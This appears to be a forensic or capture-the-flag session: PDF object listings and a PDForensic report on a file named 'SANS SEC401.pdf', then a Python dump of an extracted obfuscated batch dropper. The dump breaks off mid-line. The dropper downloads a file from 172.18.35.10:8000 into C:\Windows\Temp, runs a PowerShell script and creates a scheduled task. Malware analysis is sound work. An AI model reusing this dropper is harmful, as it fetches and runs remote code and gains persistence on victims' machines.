2304      subtype                   Type1
2303      type                      Font
2303      subtype                   Type1
2302      type                      Font
2302      subtype                   Type1
2301      type                      Font
2301      subtype                   Type1
2300      type                      Font
2300      subtype                   Type1
2299      type                      Font
2299      subtype                   Type1
2298      type                      Font
2298      subtype                   Type1
2297      type                      Font
2297      subtype                   Type1
2296      type                      Font
2296      subtype                   Type0
2295      type                      Font
2295      subtype                   Type1
2294      type                      Font
2294      subtype                   Type1
2293      type                      Font
2293      subtype                   Type1
2292      type                      Font
2292      subtype                   Type1
2291      type                      Font
2291      subtype                   Type1
2290      type                      Font
2290      subtype                   Type1
2289      type                      Font
2289      subtype                   Type1
2288      type                      Font
2288      subtype                   Type1
2287      type                      Font
2287      subtype                   Type1
2286      type                      Font
2286      subtype                   Type1
2285      type                      Font
2285      subtype                   Type1
2284      type                      Font
2284      subtype                   Type0
2283      type                      Font
2283      subtype                   Type1
2282      type                      Font
2282      subtype                   Type1
2281      type                      Font
2281      subtype                   Type1
2280      type                      Font
2280      subtype                   Type1
2279      type                      Font
2279      subtype                   Type1
2278      type                      Font
2278      subtype                   Type1
2277      type                      Font
2277      subtype                   Type1
2276      type                      Font
2276      subtype                   Type0
2275      type                      Font
2275      subtype                   Type1
2274      type                      Font
2274      subtype                   Type1
2273      type                      Font
2273      subtype                   Type1
2272      type                      Font
2272      subtype                   Type1
2271      type                      Font
2271      subtype                   Type1
2270      type                      Font
2270      subtype                   Type1
2269      type                      Font
2269      subtype                   Type1
2268      type                      Font
2268      subtype                   Type1
2267      type                      Font
2267      subtype                   Type1
2266      type                      Font
2266      subtype                   Type1
2265      type                      Font
2265      subtype                   Type1
2264      type                      Font
2264      subtype                   Type1
2263      type                      Font
2263      subtype                   Type1
2262      type                      Font
2262      subtype                   Type1
2261      type                      Font
2261      subtype                   Type1
2260      type                      Font
2260      subtype                   Type1
2259      type                      Font
2259      subtype                   Type1
2258      type                      Font
2258      subtype                   Type1
2257      type                      Font
2257      subtype                   Type1
2256      type                      Font
2256      subtype                   Type1
2255      type                      Font
2255      subtype                   Type1
2254      type                      Font
2254      subtype                   Type1
2253      type                      Font
2253      subtype                   Type1
2252      type                      Font
2252      subtype                   Type1
2251      type                      Font
2251      subtype                   Type1
2250      type                      Font
2250      subtype                   Type1
2249      type                      Font
2249      subtype                   Type1
2248      type                      Font
2248      subtype                   Type1
2247      type                      Font
2247      subtype                   Type1
2246      type                      Font
2246      subtype                   Type1
2245      type                      Font
2245      subtype                   Type1
2244      type                      Font
2244      subtype                   Type1
2243      type                      Font
2243      subtype                   Type1
2242      type                      Font
2242      subtype                   Type1
2241      type                      Font
2241      subtype                   Type1
2240      type                      Font
2240      subtype                   Type1
2239      type                      Font
2239      subtype                   Type0
2238      type                      Font
2238      subtype                   Type1
2237      type                      Font
2237      subtype                   Type1
2236      type                      Font
2236      subtype                   Type1
2235      type                      Font
2235      subtype                   Type1
2234      type                      Font
2234      subtype                   Type1
2233      type                      Font
2233      subtype                   Type1
2232      type                      Font
2232      subtype                   Type1
2231      type                      Font
2231      subtype                   Type0
2230      type                      Font
2230      subtype                   Type1
2229      type                      Font
2229      subtype                   Type1
2228      type                      Font
2228      subtype                   Type1
2227      type                      Font
2227      subtype                   Type1
2226      type                      Font
2226      subtype                   Type1
2225      type                      Font
2225      subtype                   Type1
2225      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 984/Length 819/N 100/Type/ObjStm>'
2225      type                      ObjStm
2380      type                      Font
2380      subtype                   Type1
2379      type                      Font
2379      subtype                   Type1
2378      type                      Font
2378      subtype                   Type1
2377      type                      Font
2377      subtype                   Type1
2376      type                      Font
2376      subtype                   Type1
2375      type                      Font
2375      subtype                   Type1
2374      type                      Font
2374      subtype                   Type1
2373      type                      Font
2373      subtype                   Type1
2372      type                      Font
2372      subtype                   Type1
2371      type                      Font
2371      subtype                   Type1
2370      type                      Font
2370      subtype                   Type1
2369      type                      Font
2369      subtype                   Type1
2368      type                      Font
2368      subtype                   Type1
2367      type                      Font
2367      subtype                   Type1
2366      type                      Font
2366      subtype                   Type0
2365      type                      Font
2365      subtype                   Type1
2364      type                      Font
2364      subtype                   Type1
2363      type                      Font
2363      subtype                   Type1
2362      type                      Font
2362      subtype                   Type1
2361      type                      Font
2361      subtype                   Type1
2360      type                      Font
2360      subtype                   Type1
2359      type                      Font
2359      subtype                   Type1
2358      type                      Font
2358      subtype                   Type1
2357      type                      Font
2357      subtype                   Type1
2356      type                      Font
2356      subtype                   Type1
2355      type                      Font
2355      subtype                   Type1
2354      type                      Font
2354      subtype                   Type1
2353      type                      Font
2353      subtype                   Type1
2352      type                      Font
2352      subtype                   Type1
2351      type                      Font
2351      subtype                   Type1
2350      type                      Font
2350      subtype                   Type1
2349      type                      Font
2349      subtype                   Type1
2348      type                      Font
2348      subtype                   Type1
2347      type                      Font
2347      subtype                   Type1
2346      type                      Font
2346      subtype                   Type1
2345      type                      Font
2345      subtype                   Type0
2344      type                      Font
2344      subtype                   Type1
2343      type                      Font
2343      subtype                   Type1
2342      type                      Font
2342      subtype                   Type1
2341      type                      Font
2341      subtype                   Type1
2340      type                      Font
2340      subtype                   Type1
2339      type                      Font
2339      subtype                   Type1
2338      type                      Font
2338      subtype                   Type1
2337      type                      Font
2337      subtype                   Type1
2336      type                      Font
2336      subtype                   Type1
2335      type                      Font
2335      subtype                   Type1
2334      type                      Font
2334      subtype                   Type1
2333      type                      Font
2333      subtype                   Type1
2332      type                      Font
2332      subtype                   Type1
2331      type                      Font
2331      subtype                   Type1
2330      type                      Font
2330      subtype                   Type1
2329      type                      Font
2329      subtype                   Type1
2328      type                      Font
2328      subtype                   Type1
2327      type                      Font
2327      subtype                   Type1
2326      type                      Font
2326      subtype                   Type1
2325      type                      Font
2325      subtype                   Type1
2325      stream_object             '\r<</Extends 905 0 R/Filter/FlateDecode/First 543/Length 541/N 56/Type/ObjStm>'
2325      type                      ObjStm
2383      type                      Encoding
2382      type                      Font
2382      subtype                   Type1
2381      type                      Font
2381      subtype                   Type1
2381      stream_object             '\r<</Filter/FlateDecode/First 24/Length 640/N 3/Type/ObjStm>'
2381      type                      ObjStm
921       type                      Metadata
921       subtype                   XML
2384      type                      Pages
2384      stream_object             '\r<</Filter/FlateDecode/First 7/Length 612/N 1/Type/ObjStm>'
2384      type                      ObjStm
2385      date                      "D:20180614164602+01'00'"
2385      date                      "D:20180615090059+02'00'"
2385      stream_object             '\r<</Filter/FlateDecode/First 7/Length 138/N 1/Type/ObjStm>'
2385      type                      ObjStm
924       type                      XRef
-1        startxref                 
-1        eof_tag                   '%%EOF\r'
{
    "tool": "PDForensic",
    "version": "0.3.0",
    "file": "SANS SEC401.pdf",
    "date": "2024-09-08T09:35:04.665554",
    "malicious": {
        "score": "50%",
        "types": [
            "stream_object"
        ]
    },
    "syntax_token": {
        "found": 29,
        "processed": 2966
    },
    "objects": {
        "found": 23,
        "counter": {
            "type - Font": 1458,
            "subtype - Type1": 1349,
            "subtype - Type0": 109,
            "type - ObjStm": 18,
            "type - XRef": 2,
            "type - Encoding": 1,
            "type - Metadata": 1,
            "subtype - XML": 1,
            "type - Pages": 1
        }
    },
    "filters": {
        "ids": [],
        "types": [],
        "strings": [],
        "regex": [],
        "raw data - hexadecimal": []
    }
}

C:\Users\Administrator\Downloads\ctf>python
Python 3.12.1 (tags/v3.12.1:2305ca5, Dec  7 2023, 22:03:25) [MSC v.1937 64 bit (AMD64)] on win32
Type "help", "copyright", "credits" or "license" for more information.
>>> a = open("SANS SEC401.pdf.malware", "rb").read()
>>> len(a)
10724
>>> a
b'\xff\xfe&@cls&@set "\xb9\xc3XV\xc3=MU@7cq4nGzJI8EwBRmCrsQYdxpTZWbfOgu5yA6VlKNh2eDo10FkHaXS3tv i9jLP"\n%\xb9\xc3XV\xc3:~2,1%%\xb9\xc3XV\xc3:~20,1%%\xb9\xc3XV\xc3:~44,1%%\xb9\xc3XV\xc3:~56,1%%\xb9\xc3XV\xc3:~58,1%"\x85\xa3%\xb9\xc3XV\xc3:~51,1%\xa5=%\xb9\xc3XV\xc3:~13,1%%\xb9\xc3XV\xc3:~18,1%%\xb9\xc3XV\xc3:~49,1%%\xb9\xc3XV\xc3:~24,1%%\xb9\xc3XV\xc3:~61,1%%\xb9\xc3XV\xc3:~44,1%%k\xa4\xc3gHi\xc3%%\xb9\xc3XV\xc3:~5,1%%\xb9\xc3XV\xc3:~33,1%%\xb9\xc3XV\xc3:~6,1%%\xb9\xc3XV\xc3:~51,1%%\xb9\xc3XV\xc3:~39,1%%\xb9\xc3XV\xc3:~42,1%%\xb9\xc3XV\xc3:~36,1%%\xb9\xc3XV\xc3:~38,1%%\xb9\xc3XV\xc3:~54,1%%\xb9\xc3XV\xc3:~29,1%%\xb9\xc3XV\xc3:~22,1%%\xc3\xc3\xc3I\xc3Rz%%\xb9\xc3XV\xc3:~48,1%%\xb9\xc3XV\xc3:~23,1%%\xb9\xc3XV\xc3:~32,1%%\xb9\xc3XV\xc3:~58,1%%\xb9\xc3XV\xc3:~30,1%%\xb9\xc3XV\xc3:~16,1%%\xb9\xc3XV\xc3:~40,1%%\xb9\xc3XV\xc3:~15,1%%\xb9\xc3XV\xc3:~25,1%%\xb9\xc3XV\xc3:~57,1%%\xb9\xc3XV\xc3:~27,1%%\xb9\xc3XV\xc3:~7,1%%\xb9\xc3XV\xc3:~63,1%%\xb9\xc3XV\xc3:~46,1%%\xb9\xc3XV\xc3:~41,1%%\xb9\xc3XV\xc3:~21,1%%\xb9\xc3XV\xc3:~11,1%%\xb9\xc3XV\xc3:~52,1%%\xb9\xc3XV\xc3:~60,1%%\xb9\xc3XV\xc3:~2,1%%\xb9\xc3XV\xc3:~47,1%%\xb9\xc3XV\xc3:~4,1%%\xb9\xc3XV\xc3:~59,1%%\xb9\xc3XV\xc3:~14,1%%\xb9\xc3XV\xc3:~3,1%%\xb9\xc3XV\xc3:~53,1%%\xb9\xc3XV\xc3:~45,1%%\xb9\xc3XV\xc3:~17,1%%\xb9\xc3XV\xc3:~19,1%%\xb9\xc3XV\xc3:~31,1%%\xb9\xc3XV\xc3:~26,1%%\xb9\xc3XV\xc3:~56,1%%\xb9\xc3XV\xc3:~43,1%%\xb9\xc3XV\xc3:~12,1%%\xb9\xc3XV\xc3:~9,1%%\xb9\xc3XV\xc3:~34,1%%\xb9\xc3XV\xc3:~20,1%%\xb9\xc3XV\xc3:~55,1%%\xb9\xc3XV\xc3:~50,1%%\xb9\xc3XV\xc3:~28,1%%\xb9\xc3XV\xc3:~10,1%%\xb9\xc3XV\xc3:~8,1%%\xb9\xc3XV\xc3:~1,1%%\xb9\xc3XV\xc3:~0,1%%\xb9\xc3XV\xc3:~62,1%%\xb9\xc3XV\xc3:~35,1%%\xb9\xc3XV\xc3:~37,1%"\n%\x85\xa3H\xa5:~36,1%%\x85\xa3H\xa5:~53,1%%\x85\xa3H\xa5:~5,1%%\x85\xa3H\xa5:~48,1%%\x85\xa3H\xa5:~20,1%"\xaf\xc3\xc3\xb1%\x85\xa3H\xa5:~46,1%=%\x85\xa3H\xa5:~19,1%%\x85\xa3H\xa5:~43,1%%\x85\xa3H\xa5:~21,1%%\x85\xa3H\xa5:~27,1%%\x85\xa3H\xa5:~52,1%%\x85\xa3H\xa5:~33,1%%\x85\xa3H\xa5:~23,1%%\x85\xa3H\xa5:~1,1%%\x85\xa3H\xa5:~46,1%%\x85\xa3H\xa5:~10,1%%\x85\xa3H\xa5:~32,1%%\x85\xa3H\xa5:~62,1%%\x85\xa3H\xa5:~35,1%%\x85\xa3H\xa5:~17,1%%\x85\xa3H\xa5:~54,1%%\x85\xa3H\xa5:~0,1%%\x85\xa3H\xa5:~34,1%%\x85\xa3H\xa5:~50,1%%\x85\xa3H\xa5:~60,1%%\x85\xa3H\xa5:~37,1%%\x85\xa3H\xa5:~29,1%%\x85\xa3H\xa5:~12,1%%\x85\xa3H\xa5:~9,1%%\x85\xa3H\xa5:~49,1%%\x85\xa3H\xa5:~26,1%%\x85\xa3H\xa5:~28,1%%\x85\xa3H\xa5:~40,1%%\x85\xa3H\xa5:~39,1%%\x85\xa3H\xa5:~31,1%%\x85\xa3H\xa5:~58,1%%\x85\xa3H\xa5:~5,1%%\x85\xa3H\xa5:~47,1%%\x85\xa3H\xa5:~16,1%%\x85\xa3H\xa5:~8,1%%\x85\xa3H\xa5:~25,1%%\x85\xa3H\xa5:~63,1%%\x85\xa3H\xa5:~6,1%%\x85\xa3H\xa5:~4,1%%\x85\xa3H\xa5:~14,1%%\x85\xa3H\xa5:~38,1%%\x85\xa3H\xa5:~59,1%%\x85\xa3H\xa5:~61,1%%\x85\xa3H\xa5:~36,1%%\x85\xa3H\xa5:~2,1%%\x85\xa3H\xa5:~20,1%%\x85\xa3H\xa5:~57,1%%\x85\xa3H\xa5:~55,1%%\x85\xa3H\xa5:~41,1%%R\xa1\xa2FQW\xb9%%\x85\xa3H\xa5:~44,1%%\x85\xa3H\xa5:~56,1%%\x85\xa3H\xa5:~51,1%%\x85\xa3H\xa5:~22,1%%\x85\xa3H\xa5:~3,1%%\x85\xa3H\xa5:~15,1%%\x85\xa3H\xa5:~7,1%%\x85\xa3H\xa5:~45,1%%\x85\xa3H\xa5:~24,1%%\x85\xa3H\xa5:~53,1%%\x85\xa3H\xa5:~48,1%%\x85\xa3H\xa5:~18,1%%\x85\xa3H\xa5:~13,1%%\x85\xa3H\xa5:~30,1%%\x85\xa3H\xa5:~11,1%%\x85\xa3H\xa5:~42,1%"\n%\xaf\xc3\xc3\xb1O:~42,1%%\xaf\xc3\xc3\xb1O:~57,1%%\xaf\xc3\xc3\xb1O:~30,1%%\xaf\xc3\xc3\xb1O:~58,1%%\xaf\xc3\xc3\xb1O:~44,1%"%\xaf\xc3\xc3\xb1O:~39,1%%\xaf\xc3\xc3\xb1O:~45,1%%\xaf\xc3\xc3\xb1O:~61,1%%\xaf\xc3\xc3\xb1O:~10,1%=%\xaf\xc3\xc3\xb1O:~58,1%%\xaf\xc3\xc3\xb1O:~39,1%%\xaf\xc3\xc3\xb1O:~18,1%%\xaf\xc3\xc3\xb1O:~0,1%%\xaf\xc3\xc3\xb1O:~15,1%%\xaf\xc3\xc3\xb1O:~11,1%%\xaf\xc3\xc3\xb1O:~9,1%%\xaf\xc3\xc3\xb1O:~42,1%%\xaf\xc3\xc3\xb1O:~32,1%%\xaf\xc3\xc3\xb1O:~23,1%%\xaf\xc3\xc3\xb1O:~14,1%%\xaf\xc3\xc3\xb1O:~60,1%%\xaf\xc3\xc3\xb1O:~52,1%%u\xc3\xc3\xc3PNE%%\xaf\xc3\xc3\xb1O:~8,1%%\xaf\xc3\xc3\xb1O:~38,1%%pE\xc3n\xc3ak%%\xaf\xc3\xc3\xb1O:~10,1%%\xaf\xc3\xc3\xb1O:~7,1%%\xaf\xc3\xc3\xb1O:~24,1%%\xaf\xc3\xc3\xb1O:~62,1%%\xaf\xc3\xc3\xb1O:~61,1%%\xaf\xc3\xc3\xb1O:~36,1%%\xaf\xc3\xc3\xb1O:~59,1%%\xaf\xc3\xc3\xb1O:~31,1%%\xaf\xc3\xc3\xb1O:~1,1%%\xc3\xc3Yy\x96\xc3\x9c%%\xaf\xc3\xc3\xb1O:~57,1%%\xaf\xc3\xc3\xb1O:~21,1%%G\xad\xbaQ\xa2W\xc3%%\xaf\xc3\xc3\xb1O:~63,1%%\xaf\xc3\xc3\xb1O:~4,1%%\xaf\xc3\xc3\xb1O:~33,1%%\xaf\xc3\xc3\xb1O:~2,1%%\xaf\xc3\xc3\xb1O:~17,1%%\xaf\xc3\xc3\xb1O:~3,1%%\xa7L\xa3g\xc3\xc3Q%%\xaf\xc3\xc3\xb1O:~22,1%%\xaf\xc3\xc3\xb1O:~51,1%%\xaf\xc3\xc3\xb1O:~28,1%%\xaf\xc3\xc3\xb1O:~56,1%%\xaf\xc3\xc3\xb1O:~50,1%%\xaf\xc3\xc3\xb1O:~35,1%%\xaf\xc3\xc3\xb1O:~16,1%%\xaf\xc3\xc3\xb1O:~19,1%%\xaf\xc3\xc3\xb1O:~49,1%%\xc3\xad\xc3\xb1m\xc3\xc3%%\xaf\xc3\xc3\xb1O:~20,1%%\xaf\xc3\xc3\xb1O:~54,1%%\xaf\xc3\xc3\xb1O:~46,1%%\xaf\xc3\xc3\xb1O:~53,1%%\xaf\xc3\xc3\xb1O:~5,1%%\xaf\xc3\xc3\xb1O:~55,1%%\xaf\xc3\xc3\xb1O:~25,1%%\xaf\xc3\xc3\xb1O:~26,1%%\xaf\xc3\xc3\xb1O:~37,1%%\xc3l\xad\x89Ay\xc3%%\xaf\xc3\xc3\xb1O:~43,1%%\xaf\xc3\xc3\xb1O:~29,1%%\xaf\xc3\xc3\xb1O:~13,1%%\xaf\xc3\xc3\xb1O:~44,1%%\xaf\xc3\xc3\xb1O:~6,1%%\xaf\xc3\xc3\xb1O:~40,1%%\xaf\xc3\xc3\xb1O:~30,1%%\xaf\xc3\xc3\xb1O:~27,1%%\xaf\xc3\xc3\xb1O:~34,1%%\xaf\xc3\xc3\xb1O:~12,1%%\xaf\xc3\xc3\xb1O:~48,1%%\xaf\xc3\xc3\xb1O:~47,1%%\xaf\xc3\xc3\xb1O:~41,1%%\xaf\xc3\xc3\xb1O:~45,1%"\n%cJoQ:~7,1%%\xc3\xb1\xbbG\xa3\xc3_%%cJoQ:~24,1%%cJoQ:~56,1%%cJoQ:~0,1%%cJoQ:~53,1%"%cJoQ:~33,1%\xa8\xc3=%cJoQ:~37,1%%cJoQ:~40,1%%cJoQ:~52,1%%\xc3a\xc3\xc3\xc3\xa2\xad%%cJoQ:~39,1%%cJoQ:~56,1%%cJoQ:~47,1%%cJoQ:~14,1%%\xabO\xa7\xad\xc3xZ%%cJoQ:~62,1%%cJoQ:~46,1%%cJoQ:~10,1%%cJoQ:~15,1%%cJoQ:~59,1%%\xc3AGk\xc3\xb9\xc3%%cJoQ:~20,1%%\xc3\xc3\x89eh\xc3\xa9%%cJoQ:~29,1%%cJoQ:~48,1%%cJoQ:~17,1%%\xa0\xc3\xc3Nux\xa2%%cJoQ:~31,1%%cJoQ:~55,1%%cJoQ:~24,1%%cJoQ:~60,1%%cJoQ:~23,1%%cJoQ:~49,1%%cJoQ:~2,1%%cJoQ:~3,1%%cJoQ:~53,1%%cJoQ:~58,1%%cJoQ:~54,1%%cJoQ:~9,1%%cJoQ:~63,1%%cJoQ:~4,1%%cJoQ:~25,1%%cJoQ:~45,1%%cJoQ:~36,1%%cJoQ:~6,1%%cJoQ:~12,1%%cJoQ:~30,1%%cJoQ:~22,1%%cJoQ:~11,1%%cJoQ:~50,1%%cJoQ:~38,1%%cJoQ:~51,1%%cJoQ:~19,1%%cJoQ:~5,1%%cJoQ:~13,1%%cJoQ:~18,1%%cJoQ:~61,1%%cJoQ:~57,1%%cJoQ:~43,1%%cJoQ:~21,1%%cJoQ:~8,1%%cJoQ:~44,1%%\xc3oOb\xa8F\xbb%%cJoQ:~34,1%%cJoQ:~1,1%%cJoQ:~32,1%%cJoQ:~28,1%%cJoQ:~35,1%%cJoQ:~42,1%%cJoQ:~26,1%%cJoQ:~0,1%%cJoQ:~33,1%%cJoQ:~7,1%%cJoQ:~27,1%%cJoQ:~16,1%%cJoQ:~41,1%"\n%R\xa8\xc3:~60,1%%R\xa8\xc3:~18,1%%R\xa8\xc3:~4,1%%R\xa8\xc3:~58,1%%R\xa8\xc3:~24,1%"%R\xa8\xc3:~7,1%%R\xa8\xc3:~32,1%%R\xa8\xc3:~26,1%%R\xa8\xc3:~37,1%=%R\xa8\xc3:~34,1%%R\xa8\xc3:~63,1%%R\xa8\xc3:~46,1%%R\xa8\xc3:~27,1%%mK\xc3_uz\xae%%R\xa8\xc3:~48,1%%R\xa8\xc3:~0,1%%R\xa8\xc3:~59,1%%R\xa8\xc3:~13,1%%R\xa8\xc3:~51,1%%R\xa8\xc3:~17,1%%R\xa8\xc3:~16,1%%R\xa8\xc3:~55,1%%R\xa8\xc3:~36,1%%R\xa8\xc3:~23,1%%R\xa8\xc3:~52,1%%R\xa8\xc3:~3,1%%R\xa8\xc3:~35,1%%R\xa8\xc3:~19,1%%R\xa8\xc3:~37,1%%R\xa8\xc3:~26,1%%R\xa8\xc3:~60,1%%R\xa8\xc3:~41,1%%R\xa8\xc3:~1,1%%R\xa8\xc3:~62,1%%R\xa8\xc3:~2,1%%R\xa8\xc3:~44,1%%R\xa8\xc3:~12,1%%R\xa8\xc3:~33,1%%R\xa8\xc3:~56,1%%R\xa8\xc3:~22,1%%R\xa8\xc3:~61,1%%R\xa8\xc3:~45,1%%\x9c\xc3A\xc3\xc3rx%%R\xa8\xc3:~40,1%%R\xa8\xc3:~42,1%%R\xa8\xc3:~10,1%%\xa0k\xc3W\xa7\x84\xc3%%R\xa8\xc3:~9,1%%R\xa8\xc3:~20,1%%R\xa8\xc3:~49,1%%R\xa8\xc3:~18,1%%R\xa8\xc3:~53,1%%R\xa8\xc3:~38,1%%R\xa8\xc3:~29,1%%R\xa8\xc3:~21,1%%R\xa8\xc3:~57,1%%U\xc3\xa4\xb3\xa7\xa3R%%R\xa8\xc3:~14,1%%R\xa8\xc3:~11,1%%R\xa8\xc3:~31,1%%R\xa8\xc3:~30,1%%R\xa8\xc3:~39,1%%R\xa8\xc3:~47,1%%R\xa8\xc3:~24,1%%R\xa8\xc3:~58,1%%R\xa8\xc3:~54,1%%R\xa8\xc3:~6,1%%R\xa8\xc3:~25,1%%R\xa8\xc3:~43,1%%R\xa8\xc3:~4,1%%R\xa8\xc3:~7,1%%R\xa8\xc3:~28,1%%R\xa8\xc3:~50,1%%R\xa8\xc3:~15,1%%R\xa8\xc3:~5,1%%R\xa8\xc3:~32,1%%R\xa8\xc3:~8,1%"\n%LzKV:~6,1%%\xc3\xc3k\xb1\xa1At%%LzKV:~41,1%%LzKV:~29,1%%LzKV:~50,1%"%LzKV:~8,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~44,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~56,1%.%LzKV:~50,1%%LzKV:~37,1%%c\xbb\xc3C\xc3\xc3p%%LzKV:~21,1%%LzKV:~28,1%%LzKV:~50,1%%LzKV:~42,1%%LzKV:~28,1%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~50,1%%LzKV:~13,1%%LzKV:~21,1%%LzKV:~51,1%%LzKV:~50,1%%LzKV:~25,1%%LzKV:~48,1%%LzKV:~14,1%%LzKV:~49,1%%LzKV:~56,1%%LzKV:~4,1%"\r\n%LzKV:~14,1%%LzKV:~4,1%%LzKV:~50,1%%LzKV:~23,1%%\xc3\xc3uS\xacM\xc3%:\\Windows\\Temp\r\n\r\n%LzKV:~59,1%%LzKV:~2,1%%k\xc3\xaeMF\xc3\xb2%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~48,1%%LzKV:~4,1%%LzKV:~17,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~63,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~38,1%%LzKV:~7,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~50,1%%LzKV:~8,1%%LzKV:~21,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~13,1%%LzKV:~50,1%/%LzKV:~4,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~61,1%%LzKV:~27,1%%LzKV:~21,1%%LzKV:~48,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~54,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~2,1%%LzKV:~51,1%%LzKV:~33,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%%LzKV:~50,1%%LzKV:~25,1%%LzKV:~51,1%%LzKV:~51,1%%LzKV:~54,1%://172.18.35.10:8000/amanwhogetsnorest.jpg%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\amanwhogetsnorest.jpg\r\n\r\n%LzKV:~14,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~51,1%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~4,1%%LzKV:~56,1%%LzKV:~14,1%%LzKV:~21,1%%LzKV:~4,1%%LzKV:~56,1%%LzKV:~50,1%%LzKV:~48,1%%LzKV:~17,1%%LzKV:~48,1%%\xc3l\xb9oC\xa9W%%LzKV:~61,1%%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~13,1%%LzKV:~56,1%%LzKV:~51,1%%LzKV:~38,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~38,1%%LzKV:~51,1%.%LzKV:~42,1%%LzKV:~54,1%%LzKV:~13,1%%LzKV:~50,1%%LzKV:~61,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~17,1%%LzKV:~48,1%%LzKV:~27,1%.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%%\xc3s\x89CTw\x9c%%LzKV:~50,1%>%LzKV:~61,1%%LzKV:~28,1%%LzKV:~27,1%\r\n%LzKV:~56,1%%T\xab\xc3VGh\xc3%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~32,1%%LzKV:~56,1%%LzKV:~51,1%-%LzKV:~23,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~27,1%%o\xc3\xbc\xbaz\xc3\xc3%%LzKV:~4,1%%LzKV:~46,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~17,1%%LzKV:~50,1%-%LzKV:~1,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~50,1%"%LzKV:~23,1%:\\Windows\\Temp"%LzKV:~50,1%^-%LzKV:~40,1%%LzKV:~2,1%%LzKV:~27,1%%\xc3\x89\xbcSf\xc3\xc3%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~50,1%^*.%LzKV:~62,1%%LzKV:~2,1%%LzKV:~54,1%%LzKV:~50,1%^|%LzKV:~50,1%%LzKV:~41,1%%LzKV:~0,1%%LzKV:~54,1%%LzKV:~48,1%%LzKV:~61,1%%LzKV:~4,1%-%LzKV:~47,1%%LzKV:~63,1%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~2,1%%LzKV:~60,1%%LzKV:~56,1%%LzKV:~50,1%-%LzKV:~36,1%%LzKV:~56,1%%\x9c\xc3sXF\xc3E%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~61,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~2,1%%LzKV:~21,1%%LzKV:~61,1%%LzKV:~1,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~50,1%"%LzKV:~23,1%:\\Windows\\Temp"%LzKV:~50,1%^-%LzKV:~40,1%%LzKV:~21,1%%LzKV:~63,1%%LzKV:~14,1%%LzKV:~56,1%%LzKV:~50,1%>%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\z.ps1\r\n%LzKV:~14,1%%LzKV:~17,1%%LzKV:~4,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~50,1%"%LzKV:~54,1%%LzKV:~21,1%%LzKV:~44,1%%LzKV:~56,1%%LzKV:~63,1%%LzKV:~38,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~27,1%%LzKV:~27,1%%LzKV:~50,1%-%LzKV:~8,1%%LzKV:~55,1%%LzKV:~1,1%%LzKV:~50,1%-%LzKV:~41,1%%LzKV:~1,1%%LzKV:~50,1%%LzKV:~11,1%%LzKV:~33,1%%LzKV:~54,1%%LzKV:~48,1%%LzKV:~38,1%%LzKV:~38,1%%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\z.ps1"\r\n\r\n%LzKV:~38,1%%LzKV:~14,1%%LzKV:~25,1%%LzKV:~51,1%%LzKV:~48,1%%LzKV:~38,1%%LzKV:~49,1%%LzKV:~38,1%%LzKV:~50,1%/%LzKV:~14,1%%LzKV:~63,1%%LzKV:~56,1%%LzKV:~48,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~50,1%/%LzKV:~38,1%%LzKV:~14,1%%LzKV:~50,1%%LzKV:~17,1%%LzKV:~2,1%%LzKV:~61,1%%Ja\xc3\xc3\x9c\xc3q%%LzKV:~28,1%%LzKV:~51,1%%LzKV:~56,1%%LzKV:~50,1%/%LzKV:~17,1%%LzKV:~21,1%%LzKV:~50,1%%LzKV:~35,1%%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~61,1%%LzKV:~50,1%"%LzKV:~44,1%%LzKV:~25,1%%LzKV:~21,1%%LzKV:~2,1%%LzKV:~38,1%%LzKV:~51,1%%LzKV:~25,1%%LzKV:~56,1%%LzKV:~59,1%%LzKV:~48,1%%LzKV:~59,1%%LzKV:~48,1%"%LzKV:~50,1%/%LzKV:~51,1%%LzKV:~63,1%%LzKV:~50,1%%LzKV:~23,1%:\\Windows\\Temp\\run.bat%LzKV:~50,1%/%LzKV:~6,1%%LzKV:~57,1%%LzKV:~50,1%%LzKV:~39,1%%LzKV:~46,1%%LzKV:~32,1%%LzKV:~39,1%%r\xaaC\xc3I\xc3U%%LzKV:~41,1%%LzKV:~53,1%%LzKV:~12,1%\r\n%LzKV:~6,1%%LzKV:~4